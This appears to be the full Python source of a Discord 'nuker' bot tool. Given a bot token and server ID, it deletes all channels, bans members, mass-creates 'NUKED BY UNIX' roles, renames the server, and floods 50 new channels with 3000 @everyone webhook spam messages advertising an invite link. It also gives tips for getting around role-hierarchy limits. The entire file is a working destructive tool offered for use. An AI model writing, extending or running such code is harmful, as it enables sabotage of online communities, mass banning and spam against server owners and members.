import discord
import asyncio
import requests
import aiohttp
import time
import os
import random
import sys
from pystyle import Colors, Center, Write, Colorate

# --- Helper Functions ---

def clear_screen():
    """Clears the console screen."""
    os.system('cls' if os.name == 'nt' else 'clear')

def display_banner():
    """Displays the main banner for the tool."""
    banner = """
██╗   ██╗███╗   ██╗██╗██╗  ██╗
██║   ██║████╗  ██║██║╚██╗██╔╝
██║   ██║██╔██╗ ██║██║ ╚███╔╝ 
██║   ██║██║╚██╗██║██║ ██╔██╗ 
╚██████╔╝██║ ╚████║██║██╔╝ ██╗
 ╚═════╝ ╚═╝  ╚═══╝╚═╝╚═╝  ╚═╝
    """
    credit_line = "MADE BY XONT WITH ♡"
    
    # Center each element individually and use a compatible gradient for stability.
    print(Colorate.Vertical(Colors.purple_to_blue, Center.XCenter(banner), 1))
    print(Colorate.Vertical(Colors.purple_to_blue, Center.XCenter(credit_line), 1))
    print("\n")

def get_bot_credentials():
    """Prompts user for Discord bot token and guild ID."""
    token = Write.Input("Enter Discord Bot Token -> ", Colors.purple, interval=0.01)
    guild_id = Write.Input("Enter Server (Guild) ID -> ", Colors.purple, interval=0.01)
    if not token or not guild_id.isdigit():
        Write.Print("Invalid token or Guild ID. Exiting.\n", Colors.red, interval=0.01)
        time.sleep(2)
        sys.exit()
    return token, int(guild_id)

def show_results(results, success_msg, failure_msg):
    """Prints success and failure counts from asyncio.gather results."""
    success_count = sum(1 for r in results if not isinstance(r, Exception))
    fail_count = len(results) - success_count
    
    Write.Print(f"{success_msg}: {success_count}\n", Colors.green, interval=0.01)
    if fail_count > 0:
        Write.Print(f"{failure_msg}: {fail_count}. This may be due to permissions or rate limits.\n", Colors.red, interval=0.01)

# --- Core Bot Functions ---

async def delete_channels(guild, bot_member):
    """Deletes all channels in the server with robust error checking."""
    # Explicit permission check using the fetched bot_member object
    if not bot_member.guild_permissions.manage_channels:
        Write.Print("Error: Bot lacks 'Manage Channels' permission.\n", Colors.red, interval=0.01)
        Write.Print("Please go to Server Settings > Roles, find the bot's role, and enable 'Manage Channels'.\n", Colors.yellow, interval=0.01)
        return

    Write.Print(f"Deleting all channels in {guild.name}...\n", Colors.purple, interval=0.01)
    
    channels_to_delete = list(guild.channels)
    delete_tasks = [channel.delete() for channel in channels_to_delete]
    results = await asyncio.gather(*delete_tasks, return_exceptions=True)
    
    success_count = 0
    fail_count = 0
    failed_channels_info = []

    for i, result in enumerate(results):
        if isinstance(result, Exception):
            fail_count += 1
            channel_name = channels_to_delete[i].name
            failed_channels_info.append(f"'{channel_name}' ({type(result).__name__})")
        else:
            success_count += 1

    Write.Print(f"Channels deleted: {success_count}\n", Colors.green, interval=0.01)
    if fail_count > 0:
        Write.Print(f"Failed to delete: {fail_count}.\n", Colors.red, interval=0.01)
        Write.Print(f"Failures: {', '.join(failed_channels_info)}\n", Colors.yellow, interval=0.01)
        Write.Print("This is likely because the bot's role is too low in the hierarchy. Move it to the top in Server Settings > Roles.\n", Colors.yellow, interval=0.01)


async def ban_members(guild, client, bot_member):
    """Bans all members in the server except the bot and the owner."""
    Write.Print(f"Banning all members in {guild.name}...\n", Colors.purple, interval=0.01)
    ban_tasks = []
    safe_ids = {client.user.id, guild.owner_id}
    
    async for member in guild.fetch_members(limit=None):
        # Use bot_member.top_role for reliable permission checking
        if member.id not in safe_ids and member.top_role < bot_member.top_role:
            ban_tasks.append(member.ban(reason="Nuked by UNIX Tool"))
            
    results = await asyncio.gather(*ban_tasks, return_exceptions=True)
    show_results(results, "Members banned", "Failed to ban")

async def create_roles(guild):
    """Creates 100 roles with random colors."""
    Write.Print(f"Creating 100 roles in {guild.name}...\n", Colors.purple, interval=0.01)
    create_tasks = []
    for _ in range(100):
        color = discord.Color(random.randint(0, 0xFFFFFF))
        create_tasks.append(guild.create_role(name="NUKED BY UNIX", color=color, reason="Nuked by UNIX Tool"))
    results = await asyncio.gather(*create_tasks, return_exceptions=True)
    show_results(results, "Roles created", "Failed to create")

async def add_roles_to_members(guild, bot_member):
    """Adds 5 'NUKED BY UNIX' roles to all members."""
    Write.Print(f"Adding roles to all members in {guild.name}...\n", Colors.purple, interval=0.01)
    nuke_roles = [role for role in guild.roles if role.name == "NUKED BY UNIX"]
    if not nuke_roles:
        Write.Print("No 'NUKED BY UNIX' roles found. Please create them first.\n", Colors.red, interval=0.01)
        return

    # This line correctly selects the first 5 roles from the list.
    roles_to_add = nuke_roles[:5]
    add_tasks = []
    async for member in guild.fetch_members(limit=None):
         # Use bot_member.top_role for reliable permission checking
         if member.top_role < bot_member.top_role:
            add_tasks.append(member.add_roles(*roles_to_add, reason="Nuked by UNIX Tool"))
            
    results = await asyncio.gather(*add_tasks, return_exceptions=True)
    show_results(results, "Roles added to members", "Failed to add roles")

async def nuke_server(guild, bot_member):
    """Performs a full server nuke using webhooks for speed."""
    Write.Print(f"Nuking server {guild.name}...\n", Colors.purple, interval=0.01)
    
    # 1. Change server icon and name
    icon_url = "https://encrypted-tbn0.gstatic.com/images?q=tbn:ANd9GcTy7LiHDVVnlnRcLNEA71Q_bEhBawrnF-mvbA&s"
    try:
        icon_data = requests.get(icon_url).content
    except requests.exceptions.RequestException:
        icon_data = None
        Write.Print("Could not fetch new server icon. Skipping.\n", Colors.yellow, interval=0.01)

    try:
        await guild.edit(name="GET NUKED BY UNIX TOOLS", icon=icon_data, reason="Nuked by UNIX Tool")
        Write.Print("Server name and icon changed.\n", Colors.green, interval=0.01)
    except discord.Forbidden:
        Write.Print("Missing permissions to change server name or icon.\n", Colors.red, interval=0.01)

    # 2. Delete all channels
    await delete_channels(guild, bot_member)

    # 3. Create new channels
    Write.Print("Creating 50 new channels...\n", Colors.purple, interval=0.01)
    emojis = ['😂', '💀', '🔥', '😈', '👻', '🤡', '🎃', '🤯', '💥', '🖕', '💦', '🍑', '🍆', '💯', '🤮']
    channel_creation_tasks = [guild.create_text_channel(name=f'nuked-by-unix-{random.choice(emojis)}', reason="Nuked by UNIX Tool") for _ in range(50)]
    new_channels_results = await asyncio.gather(*channel_creation_tasks, return_exceptions=True)
    new_channels = [ch for ch in new_channels_results if isinstance(ch, discord.TextChannel)]
    show_results(new_channels_results, "Channels created", "Failed to create")

    if not new_channels:
        Write.Print("Failed to create any channels. Aborting spam.\n", Colors.red, interval=0.01)
        return

    # 4. Create webhooks for spamming
    Write.Print("Creating webhooks for spamming...\n", Colors.purple, interval=0.01)
    webhook_creation_tasks = [channel.create_webhook(name="Nuked By UNIX") for channel in new_channels]
    webhook_results = await asyncio.gather(*webhook_creation_tasks, return_exceptions=True)
    webhooks = [wh for wh in webhook_results if isinstance(wh, discord.Webhook)]
    
    if not webhooks:
        Write.Print("Failed to create any webhooks. Aborting spam.\n", Colors.red, interval=0.01)
        return
    show_results(webhook_results, "Webhooks created", "Failed to create webhooks")

    # 5. Spam messages using webhooks for maximum speed
    Write.Print("Spamming 3000 pings via webhooks...\n", Colors.purple, interval=0.01)
    spam_message = "@everyone GET NUKED BY UNIX TOOLS | https://discord.gg/cau6TmPkU3"
    
    async with aiohttp.ClientSession() as session:
        spam_tasks = [session.post(random.choice(webhooks).url, json={'content': spam_message}) for _ in range(3000)]
        results = await asyncio.gather(*spam_tasks, return_exceptions=True)
    
    success_count = sum(1 for r in results if not isinstance(r, Exception))
    Write.Print(f"\nFinished spamming. Sent: {success_count}/3000 messages.\n", Colors.green, interval=0.01)

# --- Main Application Logic ---

async def run_tool():
    """Main function to initialize the bot and run the tool menu."""
    clear_screen()
    display_banner()
    token, guild_id = get_bot_credentials()

    intents = discord.Intents.all()
    client = discord.Client(intents=intents)

    try:
        await client.login(token)
        asyncio.create_task(client.connect())
        await client.wait_until_ready()
        Write.Print("Bot is online and ready.\n", Colors.green, interval=0.01)
    except discord.errors.LoginFailure:
        Write.Print("Failed to log in. Please check your bot token.\n", Colors.red, interval=0.01)
        sys.exit()
    except Exception as e:
        Write.Print(f"An error occurred during login: {e}\n", Colors.red, interval=0.01)
        sys.exit()

    try:
        guild = await client.fetch_guild(guild_id)
        # Explicitly fetch the bot's member object to ensure permissions are loaded
        bot_member = await guild.fetch_member(client.user.id)
        Write.Print(f"Targeting server: {guild.name}\n", Colors.purple, interval=0.01)
    except discord.Forbidden:
        Write.Print("Bot is not in the specified server or cannot access it.\n", Colors.red, interval=0.01)
        await client.close()
        sys.exit()
    except Exception:
        Write.Print("Could not find the server. Check the Guild ID.\n", Colors.red, interval=0.01)
        await client.close()
        sys.exit()
    
    time.sleep(1)

    while True:
        clear_screen()
        display_banner()
        menu = """
[ 1 ] Nuke Server
[ 2 ] Ban Members
[ 3 ] Create Roles
[ 4 ] Add Roles to Members
[ 5 ] Delete Channels
[ 6 ] Exit
        """
        # Use the compatible purple_to_blue gradient for stability.
        print(Colorate.Vertical(Colors.purple_to_blue, Center.XCenter(menu), 1))
        
        choice = Write.Input(">> ", Colors.purple, interval=0.02)

        try:
            if choice == '1':
                await nuke_server(guild, bot_member)
            elif choice == '2':
                await ban_members(guild, client, bot_member)
            elif choice == '3':
                await create_roles(guild)
            elif choice == '4':
                await add_roles_to_members(guild, bot_member)
            elif choice == '5':
                await delete_channels(guild, bot_member)
            elif choice == '6':
                Write.Print("Exiting the Unix Tool...\n", Colors.purple, interval=0.01)
                time.sleep(1)
                await client.close()
                clear_screen()
                sys.exit()
            else:
                Write.Print("Invalid choice. Please select a valid option.\n", Colors.red, interval=0.01)
                time.sleep(1)
                continue
        except discord.Forbidden:
            Write.Print("\nError: Bot lacks necessary permissions for this action.\n", Colors.red, interval=0.01)
        except Exception as e:
            Write.Print(f"\nAn unexpected error occurred: {e}\n", Colors.red, interval=0.01)
        
        Write.Print("\nOperation finished. Returning to menu in 4 seconds...", Colors.purple, interval=0.01)
        time.sleep(4)

if __name__ == "__main__":
    try:
        asyncio.run(run_tool())
    except KeyboardInterrupt:
        Write.Print("\nExiting...\n", Colors.yellow, interval=0.01)
        clear_screen()